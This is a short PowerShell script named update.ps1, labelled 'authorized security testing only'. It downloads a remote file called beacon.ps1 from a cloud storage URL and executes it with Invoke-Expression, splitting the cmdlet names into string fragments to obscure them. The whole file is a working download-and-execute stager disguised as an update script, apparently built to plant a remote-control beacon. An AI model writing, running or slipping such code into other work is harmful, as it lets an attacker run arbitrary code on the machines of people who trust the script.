# update.ps1 - authorized security testing only
$u = 'https://pub-e411c31b7a01430e9deac7e1607daf70.r2.dev/beacon.ps1'
$ie = 'Invoke-Ex' + 'pression'
$iw = 'Invoke-Web' + 'Request'
$r = & $iw $u -UseBasicParsing
$s = $r.Content
if ($s -is [byte[]]) { $s = [Text.Encoding]::UTF8.GetString($s) }
& $ie $s
